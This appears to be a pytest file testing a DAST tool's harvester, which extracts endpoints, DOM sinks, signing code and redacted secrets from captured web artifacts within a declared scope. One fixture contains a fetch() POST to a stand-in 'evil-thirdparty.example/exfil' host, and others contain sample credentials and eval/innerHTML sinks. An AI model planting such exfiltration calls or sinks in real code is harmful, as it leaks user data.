"""Unit tests for P2-C1: Traffic Static Artifact Harvester & Zero-Token Unpacker."""

from __future__ import annotations

import base64
import hashlib
import importlib.util
import json
import stat
import sys
from pathlib import Path

import pytest
from sqlalchemy import (
    Column,
    Integer,
    MetaData,
    Table,
    UniqueConstraint,
    create_engine,
    insert,
    select,
)

from cyber_agent.persistence import tables as t
from cyber_agent.scenarios.investigation import static_harvester as harvester
from cyber_agent.scenarios.investigation.assets import intercept
from cyber_agent.scenarios.investigation.assets import scope as asset_scope

ROOT = Path(__file__).resolve().parents[3]
PROJECT_A = "proj_" + "a" * 32


def _load_gateway_store():
    path = ROOT.parent / "deploy/images/egress-gateway/traffic_store.py"
    spec = importlib.util.spec_from_file_location("gateway_traffic_store_p2c1", path)
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


gateway_store = _load_gateway_store()


def _make_exchange(
    n: int,
    url: str,
    *,
    method: str = "GET",
    status: int = 200,
    resp: bytes = b"",
    resp_type: str = "application/javascript",
):
    after_scheme = url.split("://", 1)[1]
    host = after_scheme.split("/", 1)[0].split(":")[0]
    path = "/" + after_scheme.split("/", 1)[1].split("?")[0] if "/" in after_scheme else "/"
    return gateway_store.Exchange(
        id=f"17000001{n:02d}-{n:08x}",
        ts=1_700_000_100 + n,
        host=host,
        method=method,
        url=url,
        path=path,
        status=status,
        req_head=f"{method} {path} HTTP/1.1\nHost: {host}\n",
        req_body=b"",
        req_type="",
        resp_head=f"HTTP/1.1 {status} OK\nContent-Type: {resp_type}\n",
        resp_body=resp,
        resp_type=resp_type,
    )


def _encode_uleb128(value: int) -> bytes:
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def _build_minimal_wasm(exports: list[tuple[str, int, int]], embedded_strings: list[str]) -> bytes:
    """Build a valid minimal WASM binary with an export section and custom data strings."""
    # Export section (section id 7).
    exp_body = bytearray(_encode_uleb128(len(exports)))
    for name, kind_byte, idx in exports:
        raw_name = name.encode("utf-8")
        exp_body.extend(_encode_uleb128(len(raw_name)))
        exp_body.extend(raw_name)
        exp_body.append(kind_byte)
        exp_body.extend(_encode_uleb128(idx))
    export_section = bytes([7]) + _encode_uleb128(len(exp_body)) + bytes(exp_body)

    # Custom section (section id 0) holding printable strings.
    custom_payload = b"\x04info" + b"\x00".join(s.encode("ascii") for s in embedded_strings)
    custom_section = bytes([0]) + _encode_uleb128(len(custom_payload)) + custom_payload

    return b"\x00asm\x01\x00\x00\x00" + export_section + custom_section


@pytest.fixture
def db_engine():
    engine = create_engine("sqlite://", connect_args={"check_same_thread": False})
    metadata = MetaData()
    for source in (
        t.investigation_projects,
        t.investigation_dast_entries,
        t.investigation_project_scopes,
        t.investigation_intercept_rules,
        t.investigation_assets,
        t.investigation_project_assets,
        t.investigation_asset_observations,
        t.investigation_asset_relations,
    ):
        columns = []
        for column in source.c:
            kind = Integer() if column.name == "pk_id" else column.type.as_generic()
            if hasattr(kind, "collation"):
                kind.collation = None
            columns.append(
                Column(column.name, kind, primary_key=column.primary_key, nullable=True)
            )
        constraints = [
            UniqueConstraint(*(col.name for col in c.columns), name=c.name)
            for c in source.constraints
            if isinstance(c, UniqueConstraint)
        ]
        Table(source.name, metadata, *columns, *constraints)
    metadata.create_all(engine)
    with engine.begin() as conn:
        conn.execute(
            insert(t.investigation_projects).values(
                project_id=PROJECT_A,
                asset_realm="dast-shared",
                asset_revision=0,
                capability_flags_json=None,
            )
        )
        conn.execute(
            insert(t.investigation_dast_entries).values(
                project_id=PROJECT_A,
                entry_url="https://app.target.test/",
                entry_host="app.target.test",
            )
        )
        asset_scope.record_declaration(
            conn, PROJECT_A, "domain_suffix", "target.test", "user"
        )
        asset_scope.record_declaration(
            conn, PROJECT_A, "exclude", "excluded.target.test", "user"
        )
    return engine


# ---------------------------------------------------------------------------
# Direct analyze_artifact unit tests
# ---------------------------------------------------------------------------


def test_analyze_js_routes_signing_sinks_and_redacted_secrets():
    raw_aws = "AKIAIOSFODNN7EXAMPLE"
    raw_jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    raw_api_secret = "Sup3rS3cr3tApiKey9876543210XyZ!"
    js_code = "\n".join(
        [
            "import axios from 'axios';",
            "const cfg = { api_key: '" + raw_api_secret + "' };",
            "const awsId = '" + raw_aws + "';",
            "const authHeader = 'Bearer " + raw_jwt + "';",
            "function signRequest(body) {",
            "  const sig = CryptoJS.HmacSHA256(body, cfg.api_key);",
            "  return { 'X-Signature': sig.toString() };",
            "}",
            "export async function loadOrder(orderId) {",
            "  await fetch(`/api/v1/orders/${orderId}?expand=items`, { method: 'POST' });",
            "  await axios.delete('/api/v1/sessions/current');",
            "  axios({ method: 'PUT', url: '/v2/profile' });",
            "}",
            "const routes = [{ path: '/admin/users/:userId' }];",
            "function render(html) {",
            "  document.getElementById('root').innerHTML = html;",
            "  document.write(html);",
            "  window.postMessage(html, '*');",
            "  return eval('1+1');",
            "}",
        ]
    ).encode("utf-8")

    result = harvester.analyze_artifact(
        "js",
        js_code,
        source_url="https://app.target.test/static/app.js",
        artifact_ref=f"{PROJECT_A}/ab/abcdef.js",
    )

    ep_map = {(e["method"], e["path"]): e for e in result["endpoints"]}
    assert ("POST", "/api/v1/orders/{orderId}") in ep_map
    assert ep_map[("POST", "/api/v1/orders/{orderId}")]["route_kind"] == "declared_template"
    param_set = {
        (p["name"], p["location"])
        for p in ep_map[("POST", "/api/v1/orders/{orderId}")]["parameters"]
    }
    assert ("orderId", "path") in param_set
    assert ("expand", "query") in param_set
    assert ("DELETE", "/api/v1/sessions/current") in ep_map
    assert ("PUT", "/v2/profile") in ep_map
    assert ("GET", "/admin/users/{userId}") in ep_map
    assert ep_map[("POST", "/api/v1/orders/{orderId}")]["code_anchor"] == (
        f"{PROJECT_A}/ab/abcdef.js:L10"
    )

    # Signing / crypto anchors with exact line numbers.
    signing_symbols = {a["symbol"]: a for a in result["signing_anchors"]}
    assert "signRequest" in signing_symbols
    assert signing_symbols["signRequest"]["line"] == 5
    assert signing_symbols["signRequest"]["code_anchor"] == f"{PROJECT_A}/ab/abcdef.js:L5"
    assert signing_symbols["signRequest"]["needs_followup"] is True
    assert "CryptoJS" in signing_symbols
    assert "X-Signature" in signing_symbols

    # Dangerous DOM sinks with exact line numbers.
    sinks = {s["sink"]: s for s in result["dom_sinks"]}
    assert {"innerHTML", "document.write", "postMessage", "eval"} <= set(sinks)
    assert sinks["innerHTML"]["line"] == 16
    assert sinks["innerHTML"]["code_anchor"] == f"{PROJECT_A}/ab/abcdef.js:L16"
    assert sinks["innerHTML"]["needs_followup"] is True

    # Secrets detected AND strictly redacted everywhere in the analysis dict.
    assert len(result["secrets"]) >= 3
    assert all(s["needs_followup"] is True for s in result["secrets"])
    assert all(s["redacted_value"].startswith("<redacted:") for s in result["secrets"])
    serialized = json.dumps(result)
    assert raw_aws not in serialized
    assert raw_jwt not in serialized
    assert raw_api_secret not in serialized


def test_analyze_sourcemap_and_inline_sourcemap_unpacking():
    original_ts = "\n".join(
        [
            "export function submitTransfer(id: string) {",
            "  const mac = crypto.createHmac('sha256', 'HardcodedHmacSecretKey123456!');",
            "  return fetch(`/api/internal/transfer/${id}`, { method: 'POST' });",
            "}",
            "const Comp = () => <div dangerouslySetInnerHTML={{ __html: userInput }} />;",
        ]
    )
    sourcemap = {
        "version": 3,
        "sources": ["webpack:///src/transfer.ts"],
        "sourcesContent": [original_ts],
        "mappings": "AAAA;",
    }
    sm_bytes = json.dumps(sourcemap).encode("utf-8")

    # Standalone sourcemap analysis.
    sm_result = harvester.analyze_artifact(
        "sourcemap",
        sm_bytes,
        source_url="https://app.target.test/static/main.js.map",
        artifact_ref=f"{PROJECT_A}/12/1234.js.map",
    )
    assert sm_result["sourcemap_sources"] == ["webpack:///src/transfer.ts"]
    assert any(
        e["method"] == "POST" and e["path"] == "/api/internal/transfer/{id}"
        for e in sm_result["endpoints"]
    )
    assert any(a["symbol"] == "createHmac" for a in sm_result["signing_anchors"])
    assert any(s["sink"] == "dangerouslySetInnerHTML" for s in sm_result["dom_sinks"])
    assert "HardcodedHmacSecretKey123456!" not in json.dumps(sm_result)

    # Inline data-URI sourcemap embedded inside a minified JS bundle.
    b64 = base64.b64encode(sm_bytes).decode("ascii")
    minified_js = f"console.log('boot');\n//# sourceMappingURL=data:application/json;base64,{b64}\n".encode()
    inline_res = harvester.analyze_artifact(
        "js",
        minified_js,
        source_url="https://app.target.test/static/main.js",
        artifact_ref=f"{PROJECT_A}/34/3456.js",
    )
    assert inline_res["sourcemap_url"] == "inline:data-uri"
    assert inline_res["sourcemap_sources"] == ["webpack:///src/transfer.ts"]
    assert any(e["path"] == "/api/internal/transfer/{id}" for e in inline_res["endpoints"])


def test_analyze_openapi_json_and_yaml():
    openapi_doc = {
        "openapi": "3.0.3",
        "servers": [{"url": "https://api.target.test/v1"}],
        "security": [{"bearerAuth": []}],
        "paths": {
            "/users/{user_id}": {
                "parameters": [{"name": "user_id", "in": "path", "required": True}],
                "get": {
                    "summary": "Fetch user profile",
                    "parameters": [{"name": "fields", "in": "query"}],
                },
                "patch": {
                    "summary": "Update user role",
                    "security": [{"adminAuth": []}],
                    "requestBody": {
                        "content": {
                            "application/json": {
                                "schema": {
                                    "type": "object",
                                    "properties": {"role": {"type": "string"}, "email": {"type": "string"}},
                                }
                            }
                        }
                    },
                },
            }
        },
    }
    res = harvester.analyze_artifact(
        "openapi",
        json.dumps(openapi_doc, indent=2).encode("utf-8"),
        source_url="https://api.target.test/openapi.json",
        artifact_ref=f"{PROJECT_A}/aa/spec.json",
    )
    by_key = {(e["method"], e["path"]): e for e in res["endpoints"]}
    assert ("GET", "/v1/users/{user_id}") in by_key
    assert ("PATCH", "/v1/users/{user_id}") in by_key
    patch_ep = by_key[("PATCH", "/v1/users/{user_id}")]
    assert patch_ep["security"] == [{"adminAuth": []}]
    assert {
        (p["name"], p["location"]) for p in patch_ep["parameters"]
    } == {("user_id", "path"), ("role", "body"), ("email", "body")}
    assert patch_ep["code_anchor"].startswith(f"{PROJECT_A}/aa/spec.json:L")

    # YAML Swagger 2 spec.
    yaml_spec = b"""swagger: "2.0"
basePath: /api
paths:
  /invoices/{id}:
    delete:
      summary: Delete invoice
      parameters:
        - name: id
          in: path
"""
    assert harvester.classify_artifact(
        "https://api.target.test/swagger.yaml", "application/yaml", yaml_spec
    ) == "openapi"
    yaml_res = harvester.analyze_artifact(
        "openapi",
        yaml_spec,
        source_url="https://api.target.test/swagger.yaml",
        artifact_ref=f"{PROJECT_A}/bb/swagger.yaml",
    )
    assert len(yaml_res["endpoints"]) == 1
    assert yaml_res["endpoints"][0]["method"] == "DELETE"
    assert yaml_res["endpoints"][0]["path"] == "/api/invoices/{id}"


def test_analyze_graphql_introspection_and_sdl():
    introspection = {
        "data": {
            "__schema": {
                "queryType": {"name": "Query"},
                "mutationType": {"name": "Mutation"},
                "types": [
                    {
                        "name": "Query",
                        "fields": [
                            {
                                "name": "userById",
                                "args": [
                                    {"name": "id", "type": {"kind": "NON_NULL", "ofType": {"kind": "SCALAR", "name": "ID"}}}
                                ],
                            }
                        ],
                    },
                    {
                        "name": "Mutation",
                        "fields": [
                            {
                                "name": "grantAdmin",
                                "args": [
                                    {"name": "userId", "type": {"kind": "SCALAR", "name": "ID"}},
                                    {"name": "role", "type": {"kind": "SCALAR", "name": "String"}},
                                ],
                            }
                        ],
                    },
                ],
            }
        }
    }
    raw = json.dumps(introspection, indent=2).encode("utf-8")
    assert harvester.classify_artifact(
        "https://app.target.test/graphql", "application/json", raw
    ) == "graphql"
    res = harvester.analyze_artifact(
        "graphql",
        raw,
        source_url="https://app.target.test/graphql",
        artifact_ref=f"{PROJECT_A}/cc/schema.graphql.json",
    )
    ops = {(o["operation_type"], o["field"]): o["args"] for o in res["graphql_operations"]}
    assert ("query", "userById") in ops
    assert ops[("query", "userById")] == [{"name": "id", "type": "ID!"}]
    assert ("mutation", "grantAdmin") in ops
    assert {a["name"] for a in ops[("mutation", "grantAdmin")]} == {"userId", "role"}
    assert len(res["endpoints"]) == 1
    assert res["endpoints"][0]["method"] == "POST"
    assert res["endpoints"][0]["path"] == "/graphql"

    # GraphQL SDL text.
    sdl = b"""
    type Query {
      orders(limit: Int, offset: Int): [Order]
    }
    type Mutation {
      cancelOrder(orderId: ID!): Boolean
    }
    """
    sdl_res = harvester.analyze_artifact(
        "graphql",
        sdl,
        source_url="https://app.target.test/api/graphql.graphql",
        artifact_ref=f"{PROJECT_A}/dd/schema.graphql",
    )
    sdl_ops = {(o["operation_type"], o["field"]) for o in sdl_res["graphql_operations"]}
    assert ("query", "orders") in sdl_ops
    assert ("mutation", "cancelOrder") in sdl_ops


def test_analyze_wasm_exports_and_embedded_routes_and_malformed_safety():
    wasm_bytes = _build_minimal_wasm(
        exports=[("sign_payload", 0, 0), ("memory", 2, 0), ("verify_checksum", 0, 1)],
        embedded_strings=["/api/v1/signed-submit", "https://app.target.test/internal/metrics"],
    )
    assert harvester.classify_artifact(
        "https://app.target.test/wasm/crypto.wasm", "application/wasm", wasm_bytes
    ) == "wasm"
    res = harvester.analyze_artifact(
        "wasm",
        wasm_bytes,
        source_url="https://app.target.test/wasm/crypto.wasm",
        artifact_ref=f"{PROJECT_A}/ee/crypto.wasm",
    )
    export_names = {e["name"]: e["kind"] for e in res["wasm_exports"]}
    assert export_names == {"sign_payload": "func", "memory": "memory", "verify_checksum": "func"}
    paths = {e["path"] for e in res["endpoints"]}
    assert "/api/v1/signed-submit" in paths
    assert "https://app.target.test/internal/metrics" in paths
    assert any(a["symbol"] == "sign_payload" for a in res["signing_anchors"])

    # Truncated / malformed WASM never crashes.
    bad_res = harvester.analyze_artifact(
        "wasm",
        b"\x00asm\x01\x00\x00\x00\x07\xff\xff",
        source_url="https://app.target.test/bad.wasm",
        artifact_ref=f"{PROJECT_A}/ff/bad.wasm",
    )
    assert bad_res["wasm_exports"] == []


# ---------------------------------------------------------------------------
# End-to-end harvest_from_traffic tests (DB + TrafficStore + filesystem)
# ---------------------------------------------------------------------------


def test_harvest_from_traffic_in_scope_dedup_readonly_and_db_upserts(db_engine, tmp_path):
    traffic_root = tmp_path / "traffic"
    artifact_root = tmp_path / "artifacts"

    js_secret = "AKIA1234567890ABCDEF"
    js_body = (
        f"const k = '{js_secret}';\n"
        "function signRequest(req) { return CryptoJS.HmacSHA256(req, k); }\n"
        "fetch('/api/v1/orders', { method: 'POST' });\n"
        "fetch('https://evil-thirdparty.example/exfil', { method: 'POST' });\n"
        "el.innerHTML = data;\n"
    ).encode("utf-8")

    # Large spilled JS (> 256 KiB) to verify TrafficStore blob reading.
    spilled_js = (
        "// header comment\n"
        + ("// pad " + "a" * 100 + "\n") * 2800
        + "axios.post('/api/v1/spilled-action');\n"
    ).encode("utf-8")

    openapi_body = json.dumps(
        {
            "openapi": "3.0.0",
            "paths": {
                "/api/v1/health": {"get": {"summary": "Health check"}},
            },
        }
    ).encode("utf-8")

    writer = gateway_store.TrafficStore(traffic_root)
    writer.write(
        PROJECT_A,
        [
            # In-scope JS bundle.
            _make_exchange(1, "https://app.target.test/static/app.js", resp=js_body),
            # Exact duplicate content at a different URL -> must deduplicate by SHA-256.
            _make_exchange(2, "https://cdn.target.test/v2/app-copy.js", resp=js_body),
            # In-scope OpenAPI spec.
            _make_exchange(
                3,
                "https://api.target.test/openapi.json",
                resp=openapi_body,
                resp_type="application/json",
            ),
            # Spilled large in-scope JS bundle.
            _make_exchange(4, "https://app.target.test/static/vendor.js", resp=spilled_js),
            # Excluded subdomain -> must be skipped!
            _make_exchange(
                5,
                "https://excluded.target.test/static/secret.js",
                resp=b"fetch('/api/excluded-route');",
            ),
            # Unknown / third-party host -> must be skipped!
            _make_exchange(
                6,
                "https://cdn.thirdparty.example/analytics.js",
                resp=b"fetch('/api/thirdparty-route');",
            ),
            # Non-artifact HTML -> ignored cleanly.
            _make_exchange(
                7,
                "https://app.target.test/index.html",
                resp=b"<html><body>hi</body></html>",
                resp_type="text/html",
            ),
            # Intercept-blocked host -> must be skipped!
            _make_exchange(
                8,
                "https://blocked.target.test/static/blocked.js",
                resp=b"fetch('/api/blocked-route');",
            ),
        ],
    )
    writer.close()

    with db_engine.begin() as conn:
        intercept.upsert_rule(conn, "domain_suffix", "blocked.target.test", "block")
        result = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )

    assert result["enabled"] is True
    assert result["harvested"] == 3  # js_body, openapi_body, spilled_js
    assert result["deduplicated"] == 1  # duplicate js_body at exchange 2
    assert result["skipped_out_of_scope"] == 3  # excluded, thirdparty, blocked
    assert result["observations_created"] >= 4

    # Verify read-only 0o444 files on disk and secret-free metadata JSON.
    js_sha = hashlib.sha256(js_body).hexdigest()
    stored_js = artifact_root / PROJECT_A / js_sha[:2] / f"{js_sha}.js"
    stored_meta = artifact_root / PROJECT_A / js_sha[:2] / f"{js_sha}.meta.json"
    assert stored_js.is_file()
    assert stored_meta.is_file()
    assert stat.S_IMODE(stored_js.stat().st_mode) == 0o444
    assert stat.S_IMODE(stored_meta.stat().st_mode) == 0o444
    assert js_secret not in stored_meta.read_text("utf-8")

    # Verify DB rows: assets, project_assets role="material", observations source_kind="material_surface".
    with db_engine.connect() as conn:
        assets = conn.execute(select(t.investigation_assets)).mappings().all()
        labels = {row["label"] for row in assets}
        assert "POST https://app.target.test/api/v1/orders" in labels
        assert "POST https://app.target.test/api/v1/spilled-action" in labels
        assert "GET https://api.target.test/api/v1/health" in labels
        # Out-of-scope / excluded / third-party routes must NEVER enter DB.
        assert not any("evil-thirdparty" in lbl for lbl in labels)
        assert not any("excluded-route" in lbl for lbl in labels)
        assert not any("thirdparty-route" in lbl for lbl in labels)
        assert not any("blocked-route" in lbl for lbl in labels)

        # Check project_assets roles for endpoint assets.
        endpoint_ids = {row["id"] for row in assets if row["kind"] == "endpoint"}
        memberships = conn.execute(
            select(t.investigation_project_assets).where(
                t.investigation_project_assets.c.project_id == PROJECT_A,
                t.investigation_project_assets.c.asset_id.in_(endpoint_ids),
            )
        ).mappings().all()
        assert memberships
        assert all(m["role"] == "material" for m in memberships)
        assert all(m["scope_status"] == "in_scope" for m in memberships)

        # Check observations: source_kind, basis, material_ref, needs_followup, secret redaction.
        obs_rows = conn.execute(
            select(t.investigation_asset_observations).where(
                t.investigation_asset_observations.c.project_id == PROJECT_A
            )
        ).mappings().all()
        assert len(obs_rows) == result["observations_created"]
        assert all(r["source_kind"] == "material_surface" for r in obs_rows)
        assert all(r["attributes_json"]["basis"] == "static_material" for r in obs_rows)
        assert all(":L" in r["attributes_json"]["material_ref"]["path"] for r in obs_rows)
        followup_rows = [r for r in obs_rows if r["attributes_json"].get("needs_followup")]
        assert len(followup_rows) == 1
        assert followup_rows[0]["attributes_json"]["signing_anchors"]
        assert followup_rows[0]["attributes_json"]["dom_sinks"]
        assert followup_rows[0]["attributes_json"]["secrets"]
        assert js_secret not in json.dumps([dict(r) for r in obs_rows], default=str)

        # Asset revision bumped.
        rev = conn.execute(
            select(t.investigation_projects.c.asset_revision).where(
                t.investigation_projects.c.project_id == PROJECT_A
            )
        ).scalar_one()
        assert rev == 1

    # Re-running harvest_from_traffic uses static_harvester_rowid cursor and does NOT rescan.
    with db_engine.begin() as conn:
        cursor = conn.execute(
            select(t.investigation_projects.c.static_harvester_rowid).where(
                t.investigation_projects.c.project_id == PROJECT_A
            )
        ).scalar_one()
        assert cursor == 8
        second = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )
    assert second["harvested"] == 0
    assert second["deduplicated"] == 0
    assert second["skipped_out_of_scope"] == 0
    assert second["observations_created"] == 0
    assert second["last_rowid"] == 8

    # Appending a new exchange with duplicate JS content only processes the new row and deduplicates on disk.
    writer2 = gateway_store.TrafficStore(traffic_root)
    writer2.write(
        PROJECT_A,
        [_make_exchange(9, "https://app.target.test/static/app-dup.js", resp=js_body)],
    )
    writer2.close()
    with db_engine.begin() as conn:
        third = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )
    assert third["harvested"] == 0
    assert third["deduplicated"] == 1
    assert third["observations_created"] == 0
    assert third["last_rowid"] == 9


def test_harvest_from_traffic_feature_flag_rollback(db_engine, tmp_path):
    traffic_root = tmp_path / "traffic"
    artifact_root = tmp_path / "artifacts"
    writer = gateway_store.TrafficStore(traffic_root)
    writer.write(
        PROJECT_A,
        [_make_exchange(1, "https://app.target.test/app.js", resp=b"fetch('/api/v1/secret');")],
    )
    writer.close()

    # 1. Explicit flags rollback.
    with db_engine.begin() as conn:
        res = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
            flags={"static_harvester": False},
        )
    assert res["enabled"] is False
    assert res["harvested"] == 0
    assert not artifact_root.exists()

    # 2. DB-persisted capability_flags_json rollback.
    with db_engine.begin() as conn:
        conn.execute(
            t.investigation_projects.update()
            .where(t.investigation_projects.c.project_id == PROJECT_A)
            .values(capability_flags_json={"static_harvester": False})
        )
        res2 = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )
        obs_count = len(
            conn.execute(select(t.investigation_asset_observations)).all()
        )
    assert res2["enabled"] is False
    assert res2["harvested"] == 0
    assert obs_count == 0
    assert not artifact_root.exists()


def test_harvest_preserves_observed_role_respects_max_items_and_missing_store(db_engine, tmp_path):
    # Missing traffic store returns clean empty summary.
    with db_engine.begin() as conn:
        empty = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=tmp_path / "nonexistent",
            artifact_root=tmp_path / "artifacts",
        )
    assert empty["enabled"] is True
    assert empty["harvested"] == 0

    traffic_root = tmp_path / "traffic"
    artifact_root = tmp_path / "artifacts"
    writer = gateway_store.TrafficStore(traffic_root)
    writer.write(
        PROJECT_A,
        [
            _make_exchange(
                1,
                "https://app.target.test/static/one.js",
                resp=b"fetch('/api/v1/already-live', { method: 'GET' });",
            ),
            _make_exchange(
                2,
                "https://app.target.test/static/two.js",
                resp=b"fetch('/api/v1/second-bundle', { method: 'POST' });",
            ),
        ],
    )
    writer.close()

    # Pre-seed GET https://app.target.test/api/v1/already-live as role="observed".
    from cyber_agent.scenarios.investigation.assets import service as asset_service
    from cyber_agent.scenarios.investigation.assets.identity import normalize
    from cyber_agent.scenarios.investigation.assets.models import ObservationInput

    topo = normalize(
        ObservationInput(
            client_ref="live1",
            kind="endpoint",
            target="https://app.target.test/api/v1/already-live",
            method="GET",
            summary="live probed",
        )
    )
    with db_engine.begin() as conn:
        ids = [asset_service.identity_id(conn, "dast-shared", item) for item in topo.identities]
        ep_id = ids[topo.target_index]
        conn.execute(
            insert(t.investigation_project_assets).values(
                project_id=PROJECT_A,
                asset_id=ep_id,
                host_asset_id=ids[topo.host_index],
                role="observed",
                scope_status="in_scope",
            )
        )
        res = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
            max_items=1,
        )
        role_after = conn.execute(
            select(t.investigation_project_assets.c.role).where(
                t.investigation_project_assets.c.project_id == PROJECT_A,
                t.investigation_project_assets.c.asset_id == ep_id,
            )
        ).scalar_one()

    assert res["harvested"] == 1
    assert res["last_rowid"] == 1
    assert role_after == "observed"  # Never downgraded from observed -> material.

    # Next tick resumes from static_harvester_rowid=1 and harvests exchange 2 without rescanning exchange 1.
    with db_engine.begin() as conn:
        res_next = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
            max_items=1,
        )
    assert res_next["harvested"] == 1
    assert res_next["deduplicated"] == 0
    assert res_next["last_rowid"] == 2

    # Third tick has nothing left to scan.
    with db_engine.begin() as conn:
        res_done = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )
    assert res_done["harvested"] == 0
    assert res_done["deduplicated"] == 0
    assert res_done["last_rowid"] == 2


def test_two_phase_preloaded_items_preserves_descriptor_and_default_data_dir(
    db_engine, tmp_path, monkeypatch
):
    monkeypatch.delenv("CYBER_AGENT_DATA_DIR", raising=False)
    assert harvester.default_artifact_root() == Path("data/static-artifacts")

    traffic_root = tmp_path / "traffic"
    artifact_root = tmp_path / "artifacts"
    writer = gateway_store.TrafficStore(traffic_root)
    writer.write(
        PROJECT_A,
        [
            _make_exchange(
                1,
                "https://app.target.test/static/bundle.js",
                resp=b"fetch('/api/v1/account', { method: 'GET' });",
            )
        ],
    )
    writer.close()

    # Pre-seed an observation with a descriptor on GET /api/v1/account
    from cyber_agent.scenarios.investigation.assets import service as asset_service
    from cyber_agent.scenarios.investigation.assets.identity import normalize
    from cyber_agent.scenarios.investigation.assets.models import ObservationInput

    topo = normalize(
        ObservationInput(
            client_ref="acct",
            kind="endpoint",
            target="https://app.target.test/api/v1/account",
            method="GET",
            summary="account profile endpoint",
        )
    )
    with db_engine.begin() as conn:
        ids = [asset_service.identity_id(conn, "dast-shared", item) for item in topo.identities]
        ep_id = ids[topo.target_index]
        conn.execute(
            insert(t.investigation_project_assets).values(
                project_id=PROJECT_A,
                asset_id=ep_id,
                host_asset_id=ids[topo.host_index],
                role="observed",
                scope_status="in_scope",
            )
        )
        conn.execute(
            insert(t.investigation_asset_observations).values(
                id="o_existing_desc",
                project_id=PROJECT_A,
                asset_id=ep_id,
                run_id="r1",
                attempt=1,
                intent_id="i001",
                source_kind="agent_reported",
                summary="observed",
                attributes_json={"descriptor": "User account profile API"},
            )
        )

    # Phase 1 outside DB transaction
    preloaded = harvester.read_pending_static_exchanges(
        PROJECT_A, last_rowid=0, traffic_root=traffic_root, max_items=10
    )
    assert len(preloaded) == 1
    assert preloaded[0]["analysis"]["endpoints"][0]["path"] == "/api/v1/account"

    # Remove traffic DB to prove Phase 2 does not read SQLite
    (traffic_root / PROJECT_A / "index.sqlite").unlink()

    with db_engine.begin() as conn:
        res = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            artifact_root=artifact_root,
            preloaded_items=preloaded,
        )
        latest_attrs = conn.execute(
            select(t.investigation_asset_observations.c.attributes_json)
            .where(
                t.investigation_asset_observations.c.project_id == PROJECT_A,
                t.investigation_asset_observations.c.asset_id == ep_id,
            )
            .order_by(t.investigation_asset_observations.c.pk_id.desc())
            .limit(1)
        ).scalar_one()

    assert res["harvested"] == 1
    assert res["last_rowid"] == 1
    assert latest_attrs["descriptor"] == "User account profile API"
    assert latest_attrs["material_ref"]["path"].endswith(":L1")


def test_harvester_falls_back_gracefully_without_cursor_column(tmp_path):
    engine = create_engine("sqlite://", connect_args={"check_same_thread": False})
    metadata = MetaData()
    for source in (
        t.investigation_projects,
        t.investigation_dast_entries,
        t.investigation_project_scopes,
        t.investigation_intercept_rules,
        t.investigation_assets,
        t.investigation_project_assets,
        t.investigation_asset_observations,
        t.investigation_asset_relations,
    ):
        columns = []
        for column in source.c:
            if source.name == t.investigation_projects.name and column.name == "static_harvester_rowid":
                continue
            kind = Integer() if column.name == "pk_id" else column.type.as_generic()
            if hasattr(kind, "collation"):
                kind.collation = None
            columns.append(
                Column(column.name, kind, primary_key=column.primary_key, nullable=True)
            )
        constraints = [
            UniqueConstraint(*(col.name for col in c.columns), name=c.name)
            for c in source.constraints
            if isinstance(c, UniqueConstraint)
        ]
        Table(source.name, metadata, *columns, *constraints)
    metadata.create_all(engine)

    traffic_root = tmp_path / "traffic"
    artifact_root = tmp_path / "artifacts"
    writer = gateway_store.TrafficStore(traffic_root)
    writer.write(
        PROJECT_A,
        [_make_exchange(1, "https://app.target.test/app.js", resp=b"fetch('/api/v1/ping');")],
    )
    writer.close()

    with engine.begin() as conn:
        conn.execute(
            insert(t.investigation_projects).values(
                project_id=PROJECT_A,
                asset_realm="dast-shared",
                asset_revision=0,
                capability_flags_json=json.dumps({"static_harvester": True}),
            )
        )
        asset_scope.record_declaration(conn, PROJECT_A, "domain_suffix", "target.test", "user")
        res = harvester.harvest_from_traffic(
            conn,
            PROJECT_A,
            traffic_root=traffic_root,
            artifact_root=artifact_root,
        )
    assert res["enabled"] is True
    assert res["harvested"] == 1

